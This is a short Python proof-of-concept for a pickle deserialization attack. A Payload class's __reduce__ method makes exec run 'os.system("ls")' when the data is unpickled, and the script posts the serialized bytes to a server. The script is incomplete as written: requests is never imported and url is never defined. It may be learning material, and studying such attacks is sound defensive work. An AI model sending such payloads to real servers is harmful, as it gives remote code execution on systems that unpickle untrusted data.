import pickle


class Payload(object):
    def __reduce__(self):
        return exec, ('import os;os.system("ls")',)


def makePickleData(payload: Payload):
    '''
    Get serialized data from the payload object and serialize it before returning it
    '''
    return pickle.dumps(payload)


def makeRequest(data: bytes):
    '''
    Make a request to the server with the data
    '''
    return requests.post(url, data=data)


def main():
    payload = Payload()
    data = makePickleData(payload)
    response = makeRequest(data)
    print(response.text)


if __name__ == '__main__':
    main()